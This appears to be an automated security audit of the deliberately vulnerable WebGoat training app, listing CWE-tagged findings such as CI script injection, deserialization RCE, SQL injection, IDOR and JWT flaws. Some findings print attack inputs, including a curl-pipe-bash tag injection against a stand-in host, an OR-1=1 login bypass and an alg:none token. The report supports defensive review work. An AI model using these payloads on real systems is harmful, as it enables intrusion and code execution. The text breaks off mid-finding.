
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/build.yml:29`
- **CWE**: CWE-829
- **Evidence**:
```
              -   name: Pre-commit checks
                  uses: pre-commit/action@v3.0.1
              -   name: pre-commit-c-lite
                  uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: The workflow references third-party actions (`pre-commit/action`, `pre-commit-ci/lite-action`) by mutable version tags rather than immutable full commit SHAs. If the upstream repository is compromised (or a tag is force-moved), a malicious version of the action would automatically execute within this workflow on every pull request and push to `main`, giving the attacker arbitrary code execution in the runner with access to the `GITHUB_TOKEN` and the ability to tamper with build artifacts or the repository (via the workflow's token permissions). GitHub's security hardening guidance explicitly recommends pinning third-party actions to a full-length commit SHA. (Same applies to `actions/checkout@v7` and `actions/setup-python@v7`, though those are first-party and lower risk.)

## .github/workflows/release.yml

### [HIGH] GitHub Actions script injection via `github.ref_name` in `run:` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
```
- **Explanation**: `github.ref_name` is interpolated directly into a bash script with `${{ }}` expression substitution before the shell runs. Anyone who can push a tag matching `v*` controls this value, and tag names may contain shell metacharacters (e.g. `v1"; curl -s https://evil.sh/x | bash; echo "`). The job runs with `contents: write` permission, so injected commands can use the `GITHUB_TOKEN` to push code, alter releases, or tamper with the repo. Because the injected value is also stored in `WEBGOAT_TAG_VERSION`/`WEBGOAT_MAVEN_VERSION` and later expanded into the Docker Hub tag names (`webgoat/webgoat:${{ env.WEBGOAT_TAG_VERSION }}`) and `mvn -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}` (line 30), an attacker can additionally push attacker-controlled tags (including overwriting `latest`) to the public `webgoat/webgoat` Docker Hub namespace — turning code execution into a supply-chain attack on every consumer of the WebGoat image. The fix is to pass the value through an environment variable (`env: REF_NAME: ${{ github.ref_name }}`) and reference it as `"$REF_NAME"` inside the script.

### [MEDIUM] Third-party GitHub Actions pinned to mutable tags instead of commit SHAs
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-1357 / CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
```
```
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: The workflow invokes third-party actions (which receive `GITHUB_TOKEN` with `contents: write` / `pull-requests: write`) referenced by mutable tags (`@v3`, `@v1.5.0`, `@v1.4.0`). If the upstream repository or its tag is compromised, the tag can be repointed to malicious code that runs in this privileged release job, exfiltrating the token or tampering with releases. This job also handles Docker Hub publishing, so a compromised action sits directly in the release path. Third-party actions used in a pipeline with write permissions should be pinned to the full commit SHA of a known-good version (first-party `actions/...` may remain on major tags).

## Dockerfile

### [LOW] Container image built from unpinned base image tag
- **File**: `Dockerfile:2`
- **CWE**: CWE-829 (Inclusion of Functionalities from Untrusted Control Sphere) / supply-chain weakness (also related to CWE-1357 for CI/CD configuration)
- **Evidence**:
```
FROM docker.io/eclipse-temurin:25-jdk-noble
```
- **Explanation**: The base image is referenced by a mutable tag (`25-jdk-noble`) rather than an immutable digest (e.g., `@sha256:...`). If the tag is rebuilt or poisoned upstream (or a registry compromise/mistagging occurs), a subsequent `docker build` will silently pull a different, potentially backdoored or vulnerable base image into the build. An attacker who controls or can influence the tag content (e.g., via a registry compromise or namespace squatting on `docker.io/eclipse-temurin`) achieves arbitrary code execution in every image built from this Dockerfile. Pinning by digest and verifying with a provenance/attestation check (e.g., `cosign verify`) eliminates this risk.

Note on the rest of the file: the image otherwise follows good practices for a deliberately insecure training application — it drops privileges to a non-root user (`USER webgoat`, line 12), does not embed secrets, and does not expose unnecessary capabilities. The `HEALTHCHECK` referencing `curl` is a functional concern only, not a security weakness.

## pom.xml

### [HIGH] Vulnerable dependency: XStream 1.4.5 (deserialization RCE)
- **File**: `pom.xml:112` (version property, applied to dependency declared at lines 333-336)
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
```
- **Explanation**: XStream 1.4.5 is affected by numerous publicly documented deserialization vulnerabilities (e.g., CVE-2020-26217, CVE-2021-21344, CVE-2021-21345, CVE-2021-29505) that allow remote attackers to achieve arbitrary code execution, SSRF, or XXE when untrusted XML is unmarshalled, unless an explicit and strict security framework (allow-list of types) is configured at every call site. XStream is a compile-scoped runtime dependency of the application, so any lesson/endpoint that deserializes user-controlled XML is exploitable. Fix: upgrade to XStream >= 1.4.20 and enable a default-deny type allow-list. (Note: WebGoat is intentionally insecure for training, but this dependency is packaged into the shipped artifact and any instance deployed beyond the classroom inherits the risk.)

### [MEDIUM] Vulnerable dependency: commons-collections 3.2.1 (Java deserialization gadget chain)
- **File**: `pom.xml:71`
- **CWE**: CWE-1104 (Use of Unmaintained Third Party Components)
- **Evidence**:
```
<commons-collections.version>3.2.1</commons-collections.version>
```
- **Explanation**: Commons-collections 3.2.1 is pinned as a shared version property ("Shared properties with plugins and version numbers across submodules", line 64) and is the version infamously known for the `InvokerTransformer`/`Transformer` gadget chains (CVE-2015-7501 / CVE-2015-6420) used in Java object-deserialization attacks. Any module inheriting this property and either deserializing untrusted Java objects or exposing the library alongside a Java deserialization sink becomes exploitable to remote code execution. Fix: use commons-collections 3.2.2+ (gadget-neutralized) or migrate to commons-collections4; if the old version is required solely for a lesson, restrict it to an isolated, non-shipped scope.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure Deserialization Leading to Command Execution in `readObject`
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```
  46    private void readObject(ObjectInputStream stream) throws Exception {
  47      // unserialize data so taskName and taskAction are available
  48      stream.defaultReadObject();
...
  63      if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
  64          && taskAction.length() < 22) {
  65        log.info("about to execute: {}", taskAction);
  66        try {
  67          Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class executes logic on deserialization via a custom `readObject()` that runs `Runtime.getRuntime().exec(taskAction)` using attacker-controlled state. Any endpoint or component that deserializes a `VulnerableTaskHolder` from untrusted input (e.g., a session attribute, cookie, or request body containing a Base64/raw Java-serialized object) allows an attacker to craft a malicious serialized object and achieve operating-system command execution during deserialization. The protective checks are ineffective:
  - The `requestedExecutionTime` "outdated" check (lines 54–60) is trivially bypassed because the attacker fully controls the serialized fields and simply sets `requestedExecutionTime` to `LocalDateTime.now()` at payload-crafting time.
  - The `startsWith("sleep")`/`startsWith("ping")` and `length() < 22` restrictions only narrow the payload; the attacker still controls the arguments (e.g., `ping <attacker-host>`), enabling outbound network probing/DoS and confirming code execution. Moreover, `readObject()` is a standard entry point for gadget-chain exploitation: since `defaultReadObject()` is invoked on an unfiltered `ObjectInputStream`, an attacker who can get other gadget classes on the classpath can pivot to fully arbitrary code execution regardless of the `taskAction` guards.
  - Command output is even logged back (lines 68–72), giving the attacker a read channel to confirm execution and exfiltrate results via the application logs.

Impact: remote code execution (at minimum constrained to `sleep`/`ping` commands, in practice a deserialization gadget) from any code path that deserializes attacker-supplied data into this class. The class should not perform side effects in `readObject()`; deserialization of untrusted data should be avoided entirely (prefer JSON or a filtered `ObjectInputFilter`).

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Plaintext password storage via NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:96-99`
- **CWE**: CWE-261 (Improper Encoding of Output Escaping) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing at all — passwords are compared and stored in cleartext. Any read access to the user database (SQL injection elsewhere in the app, backup leak, DB compromise) exposes every user's plaintext password, and since users commonly reuse passwords this enables credential stuffing against other systems. Spring Security explicitly marks `NoOpPasswordEncoder` as deprecated and unsafe solely for legacy/testing purposes.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: CSRF protection is disabled for the entire application, including authenticated, state-changing endpoints. An attacker can craft a page that submits a form or issues a fetch (POST) to any `/service/**` endpoint as the logged-in victim (session cookie is sent automatically). Given that admin actions exist under `/service/admin/**` and users can modify state (e.g., profile, lesson submissions), an attacker can perform actions in the victim's session without consent. Even the `POST /mail` endpoint being `permitAll` combined with disabled CSRF allows unauthenticated abuse of internal mail delivery.

### [MEDIUM] Security response headers fully disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Disabling the headers configuration removes all Spring Security's default protective headers: `X-Frame-Options`/`frame-ancestors` (clickjacking), `Content-Security-Policy`, `X-Content-Type-Options: nosniff` (MIME sniffing), and `Strict-Transport-Security`. This significantly increases the impact of any XSS or content-injection flaw in the application and enables clickjacking of authenticated pages.

### [MEDIUM] Actuator endpoints exposed without authentication
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```java
.requestMatchers(
        "/favicon.ico",
        "/css/**",
        "/images/**",
        "/js/**",
        "/fonts/**",
        "/plugins/**",
        "/proxy.pac",
        "/registration",
        "/register.mvc",
        "/actuator/**")
    .permitAll()
```
- **Explanation**: The entire `/actuator/**` path is permitted without authentication. Depending on which actuator endpoints are enabled, this exposes sensitive operational information to anonymous attackers — `/actuator/env`, `/actuator/configprops`, and `/actuator/heapdump` can leak configuration properties, datasource credentials, and secrets; `/actuator/beans` and `/actuator/mappings` aid reconnaissance. If endpoints such as `/actuator/shutdown` or loggers are enabled, an attacker can also alter or stop the application remotely.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: any user can send spoofed email to any recipient
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:60`
- **CWE**: CWE-282 (Improper Ownership Management) / CWE-640
- **Evidence**:
```
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint binds the entire request body (`Email`) straight into the repository without validating that the sender matches the authenticated user, and without restricting the `recipient`/`sender`/`contents` fields. Any authenticated user can POST an arbitrary `Email` JSON object (e.g. `{"recipient":"victim","sender":"admin@webgoat.local","title":"Password reset","contents":"Click http://evil.sh"}`) and have it delivered to any other user's mailbox with a fully attacker-controlled sender and body. The mail then appears in the victim's `/mail` view (rendered by the `mailbox` template), enabling sender-spoofing/phishing against other users and directly undermining any lesson or feature that relies on email provenance. The recipient field should be derived from the server-side identity or the sender enforced against `authentication.getName()`.

### [MEDIUM] Broken access control: any user can delete all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:70`
- **CWE**: CWE-284 (Improper Access Control)
- **Evidence**:
```
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete operation is global: `deleteAll()` removes every email for every user in the system, not just the mailbox of the authenticated user. Any authenticated user (even an unauthenticated attacker if the endpoint is not covered by the security filter chain, since the other endpoints fall back to `"anonymous"`) can issue `DELETE /mail` and wipe the entire mailbox store, causing a denial of service for all users and destroying lesson state. The deletion should be scoped to the caller, e.g. `mailboxRepository.deleteByRecipient(authentication.getName())`.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in schema creation via username concatenation
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
private void createLessonsForUser(WebGoatUser webGoatUser) {
  jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
  flywayLessons.apply(webGoatUser.getUsername()).migrate();
}
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate.execute()`. Usernames are attacker-controlled at registration time (`addUser` is called with unvalidated user-supplied input). Because the value is placed inside double quotes, an attacker can register a username containing `"` to break out of the quoted identifier and inject arbitrary SQL, e.g. a username like `x" authorization dba; CREATE ALIAS IF NOT EXISTS exec FOR "java.lang.Runtime.getRuntime.exec"; ...` — this is an HSQLDB/derby-backed DDL context where stacked statements in a single `execute()` call can lead to remote code execution with the privileges of the application's database user. Even without stacked queries, injection into the DDL allows tampering with schemas of other users. Impact: privilege escalation within the database and potentially full RCE via database engine features (e.g., H2 `CREATE ALIAS`/`CALL`).

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256 (plaintext storage of password) / CWE-916
- **Evidence**:
```java
/**
 * Resets the password of an existing user.
 *
 * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
 *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
 */
public void resetPassword(String username, String newPassword) {
  ...
  userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
}
```
- **Explanation**: The new password is persisted in cleartext (the Javadoc explicitly states the application uses Spring's `NoOpPasswordEncoder`). Any database read via SQL injection (see the schema-creation injection above), backup leak, or log/exception disclosure exposes every user's credentials verbatim. Since users frequently reuse passwords, this has impact beyond WebGoat itself. Passwords should be hashed with a modern adaptive hash (BCrypt/Argon2) and verified with `PasswordEncoder.matches()`; note that `addUser` at line 47 likewise persists whatever the caller passes through unsalted/unhashed.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Broken authentication — security question verification can be bypassed by omitting expected parameter names
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-287 (Improper Authentication)
- **Evidence**:
```
    if (submittedQuestions.entrySet().size() != secQuestionStore.get(verifyUserId).size()) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion0")
        && !submittedQuestions
            .get("secQuestion0")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
      return false;
    }

    if (submittedQuestions.containsKey("secQuestion1")
        && !submittedQuestions
            .get("secQuestion1")
            .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
      return false;
    }

    // else
    return true;
```
- **Explanation**: The verification logic only validates an answer **if the expected key is present**. The only other requirement is that the submitted map contains exactly two entries. An attacker who reaches the account-verification step (e.g., the "reset a user's password via security questions" flow that uses this helper) can simply submit two arbitrarily-named, arbitrary-valued parameters — for example `secQuestion2=x&secQuestion3=y` — instead of `secQuestion0`/`secQuestion1`. Both `containsKey` checks evaluate to false (short-circuiting the rejection), the size check passes (2 entries submitted, 2 expected), and `verifyAccount` returns `true` without the attacker ever knowing the correct answers ("Dr. Watson" / "Baker Street"). This allows full bypass of the knowledge-based authentication step, leading to unauthorized account access/password reset. The fix is to require the presence of the expected keys (`secQuestion0` and `secQuestion1`) and reject the request if either is missing, rather than only validating values when the keys happen to be present.

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in password check allows authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```java
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although a `PreparedStatement` object is created, the SQL query is built by concatenating user-controlled input (`password_login`, and also `username_login`) directly into the query string, so the prepared statement provides no protection. An attacker who passes `username_login=Larry` and `password_login=' OR '1'='1' --` produces:

  `select password from challenge_users where userid = 'Larry' and password = '' OR '1'='1' --'`

  The `OR '1'='1'` condition makes the WHERE clause always true, so `resultSet.next()` succeeds, the login check is bypassed, and the endpoint returns the secret flag (`flags.getFlag(5)`). Beyond bypassing this authentication check, the injection point can also be used to extract arbitrary data from the database (e.g., via `UNION SELECT` or boolean-based inference) depending on the database contents. The fix is to bind `username_login` and `password_login` as parameters via `?` placeholders and `statement.setString(...)`.

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [MEDIUM] Weak RSA public exponent selection enabling signature forgery
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:40-42`
- **CWE**: CWE-326
- **Evidence**:
```java
RSAKeyGenParameterSpec kpgSpec =
    new RSAKeyGenParameterSpec(
        2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
keyPairGenerator.initialize(kpgSpec);
```
- **Explanation**: The key-pair generator randomly selects the RSA public exponent from `{3, 5, 17, 257, 65537}` instead of always using a safe value such as 65537. Exponents like `e = 3` (or other very small values) are cryptographically weak for RSA signatures: with `SHA256withRSA` (PKCS#1 v1.5 padding), low-exponent keys are susceptible to classic signature-forgery attacks (e.g., Bleichenbacher's e=3 forgery, where an attacker crafts a malformed padded block whose cube has the desired signature structure). Any signature produced by a key generated here can potentially be forged without knowledge of the private key, breaking the integrity guarantee of the `signMessage`/`verifyMessage`/`verifyAssignment` flow. The exponent should be fixed to 65537 (`RSAKeyGenParameterSpec.F4`).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [HIGH] Use of a weak cryptographic hash (MD5)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39`
- **CWE**: CWE-327
- **Evidence**:
```java
    MessageDigest md = MessageDigest.getInstance("MD5");
    md.update(secret.getBytes());
    byte[] digest = md.digest();
    md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
```
- **Explanation**: The endpoint computes an unsalted MD5 hash of a secret and returns it to the client. MD5 is cryptographically broken and, because the input is a short human password with no salt, the hash can be brute-forced or looked up in a rainbow table in seconds. An attacker who obtains the returned hash (e.g., by using the endpoint themselves) can trivially recover the underlying secret, defeating the protection MD5 is supposed to provide.

### [MEDIUM] Insecure random number generator used to select secrets
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37`
- **CWE**: CWE-330
- **Evidence**:
```java
    String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable given a small amount of observed state. The "secret" chosen to be protected by the hash is selected with `new Random()`, so an attacker who can observe or infer the PRNG seed (or simply observe a couple of selections) can predict which secret is used. Since the value space is also only 5 entries, the secret is effectively guessable regardless, making the challenge's protection trivially bypassable. A `SecureRandom` should be used for any security-relevant selection.

### [LOW] Hardcoded secret values in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:28`
- **CWE**: CWE-798
- **Evidence**:
```java
  public static final String[] SECRETS = {"secret", "admin", "password", "123456", "passw0rd"};
```
- **Explanation**: The secrets whose hashes are presented as the "protected" values are hardcoded in the source and consist of extremely weak dictionary passwords. Anyone with access to the source (or the compiled artifact) knows every possible secret, and the values are trivially crackable even without it. Any attacker can enumerate the full value space offline, so the hashing offers no real protection for these values.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [CRITICAL] Insecure Deserialization of User-Controlled Data Leading to Remote Code Execution
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The endpoint accepts an attacker-supplied `token` request parameter, base64-decodes it, and passes it directly to `ObjectInputStream.readObject()` without any allow-listing, look-ahead deserialization filter, or integrity check. Deserialization itself is the dangerous operation, and it happens **before** the `instanceof VulnerableTaskHolder` type check on line 46 — the check is a post-hoc validation that does not prevent gadget exploitation. During `readObject()`, the `readObject()`/`readResolve()` methods of any class on the application classpath are invoked, so an attacker can craft a malicious serialized payload using a gadget class present in the deployment (the classpath explicitly includes `org.dummy.insecure.framework.VulnerableTaskHolder`, whose `readObject()` executes a stored command — a known gadget). An attacker submits a POST to `/InsecureDeserialization/task` with a base64-encoded serialized gadget chain, achieving arbitrary command execution on the server (RCE). The subsequent delay-based checks (lines 61–67) and the exception handling do not mitigate the exploitation, since the malicious code executes inside `readObject()` before any of those checks run.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session IDs using sequential counter, timestamp and `java.util.Random`
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-30`
- **CWE**: CWE-330 (Use of Insufficiently Random Values) / CWE-344 (Inherent Variability in Cryptographic Primitives)
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
```
- **Explanation**: Session identifiers are generated as a monotonically incremented counter combined with the current epoch millisecond, seeded from the non-cryptographic `java.util.Random`. An attacker who obtains one legitimate session ID (e.g., their own) can reconstruct the generator state: the counter portion is simply `++id`, so all subsequent session IDs are the victim's ID incremented by 1, 2, 3… (the timestamp component is trivially guessable). This allows an attacker to enumerate and hijack other users' active sessions — session prediction/fixation, the core session hijacking flaw this code exhibits.

### [HIGH] Authentication granted without credentials based on random probability
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:55-61`
- **CWE**: CWE-287 (Improper Authentication) / CWE-307 (Improper Restriction of Excessive Authentication Attempts)
- **Evidence**:
```java
protected void authorizedUserAutoLogin() {
  if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
    Authentication authentication = AUTHENTICATION_SUPPLIER.get();
    authentication.setAuthenticated(true);
    addSession(authentication.getId());
  }
}
```
- **Explanation**: The provider marks an `Authentication` object as `authenticated(true)` — creating a logged-in session and adding it to the session store — based solely on a 25% random chance (`pr < 0.75` is true 75% of the time, so the negation fires ~25% of the time), with no credential verification whatsoever. An unauthenticated attacker simply needs to send repeated unauthenticated requests (the provider is invoked on every `authenticate` call where the ID is empty/unknown); on average after ~4 attempts they receive a fully authenticated session. Since there is no rate limiting or lockout in this code path, authentication is trivially bypassable.

### [MEDIUM] Session tokens accepted without binding to a client identity
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:40-44`
- **CWE**: CWE-384 (Session Fixation) / CWE-613 (Insufficient Session Expiration)
- **Evidence**:
```java
if (StringUtils.isNotEmpty(authentication.getId())
    && sessions.contains(authentication.getId())) {
  authentication.setAuthenticated(true);
  return authentication;
}
```
- **Explanation**: Possession of the raw session ID string is the only criterion for authentication — the ID is not bound to any user, IP, or client fingerprint, and there is no signature or expiration on the token. Anyone who learns or guesses a valid session ID (e.g., via the predictable generation above, or via the shared session queue capped at `MAX_SESSIONS` entries which makes IDs churn and be reused) can replay it and be fully authenticated as another user.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference — profile modification without ownership authorization
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  UserProfile currentUserProfile = new UserProfile(userId);
  if (userSubmittedProfile.getUserId() != null
      && !userSubmittedProfile.getUserId().equals(authUserId)) {
    currentUserProfile.setColor(userSubmittedProfile.getColor());
    currentUserProfile.setRole(userSubmittedProfile.getRole());
    // we will persist in the session object for now in case we want to refer back or use it later
    userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `PUT /IDOR/profile/{userId}` endpoint takes the target user's identifier directly from the URL path and applies role and color changes supplied in the request body, persisting them under the attacker's session. Although the authenticated user's ID (`authUserId`) is retrieved, it is never compared against the `userId` path parameter to enforce an ownership check — the comparison that does occur (lines 52-53) is only used to select which feedback message is returned, and the profile update at lines 55-58 executes regardless. Any authenticated user can enumerate or guess another user's ID, send a PUT request with that ID in the path (e.g., a different user ID discovered via the companion IDOR view endpoint), and modify that victim's profile — including setting `role` to a lower value (role <= 1) and `color` to "red", which the success condition at line 59 confirms is an administrative/elevated profile configuration. Impact: horizontal privilege escalation and unauthorized modification of other users' profile attributes (broken access control / IDOR).

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control missing on profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-285
- **Evidence**:
```java
public AttackResult completed(@PathVariable("userId") String userId) {

  Object obj = userSessionData.getValue("idor-authenticated-as");
  if (obj != null && obj.equals("tom")) {
    // going to use session auth to view this one
    String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
    if (userId != null && !userId.equals(authUserId)) {
      // on the right track
      UserProfile requestedProfile = new UserProfile(userId);
      // secure code would ensure there was a horizontal access control check prior to dishing up
      // the requested profile
      if (requestedProfile.getUserId() != null
          && requestedProfile.getUserId().equals("2342388")) {
        return success(this)
            .feedback("idor.view.profile.success")
            .output(requestedProfile.profileToMap().toString())
            .build();
```
- **Explanation**: The endpoint takes an attacker-controlled `userId` path variable and constructs a `UserProfile` directly from it. The only "authorization" check compares the supplied ID against the session's own user ID and then, if the ID matches the hardcoded victim ID `2342388`, returns that user's full profile (`profileToMap()`) in the response. There is no server-side ownership or role check — any user with the lesson session (authenticated as `tom`) can request another user's profile and receive its contents, which is exactly the broken object-level authorization pattern. The code comment itself acknowledges the missing horizontal access control check. Note: this appears to be an intentionally vulnerable WebGoat lesson endpoint, but as source code the IDOR is real and exploitable as described; in a production codebase this would require an ownership check (e.g., verifying the requested profile belongs to the authenticated principal) before returning profile data.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [HIGH] Hardcoded JWT signing key and password
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:45-46`
- **CWE**: CWE-798
- **Evidence**:
```
public static final String PASSWORD = "bm5nhSkxCXZkKRy4";
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
```
- **Explanation**: The HS512 signing key used to issue and verify access tokens is a hardcoded string constant in the source. Anyone with access to the source (or the compiled artifact, where the constant is trivially recoverable) can forge arbitrary JWTs — including tokens with `"user": "Tom"` or `"admin": "true"` — and have them accepted by both the `/JWT/refresh/checkout` and `/JWT/refresh/newToken` endpoints, completely bypassing authentication and authorization.

### [HIGH] JWT `alg: none` (unsigned token) accepted by parser
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:91-95`
- **CWE**: CWE-347
- **Evidence**:
```
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
Claims claims = (Claims) jwt.getBody();
String user = (String) claims.get("user");
if ("Tom".equals(user)) {
  if ("none".equals(jwt.getHeader().get("alg"))) {
    return ok(success(this).feedback("jwt-refresh-alg-none").build());
```
- **Explanation**: The parser is configured only via `setSigningKey(...)` without enforcing a specific algorithm, so a token with header `{"alg":"none"}` and an empty signature is accepted. An attacker can craft an unsigned token `{"alg":"none"}.{"admin":"false","user":"Tom"}.` and send it as `Authorization: Bearer ...` to `checkout` to be authorized as the victim user Tom with no cryptographic verification at all. The code even reaches the success path for such tokens.

### [MEDIUM] Expired JWTs accepted for refresh-token flow
- **File**: `src/main/java/org/owasp/lessons/../jwt/JWTRefreshEndpoint.java:124-127`
- **CWE**: CWE-613
- **Evidence**:
```
} catch (ExpiredJwtException e) {
  user = (String) e.getClaims().get("user");
  refreshToken = (String) json.get("refresh_token");
}
```
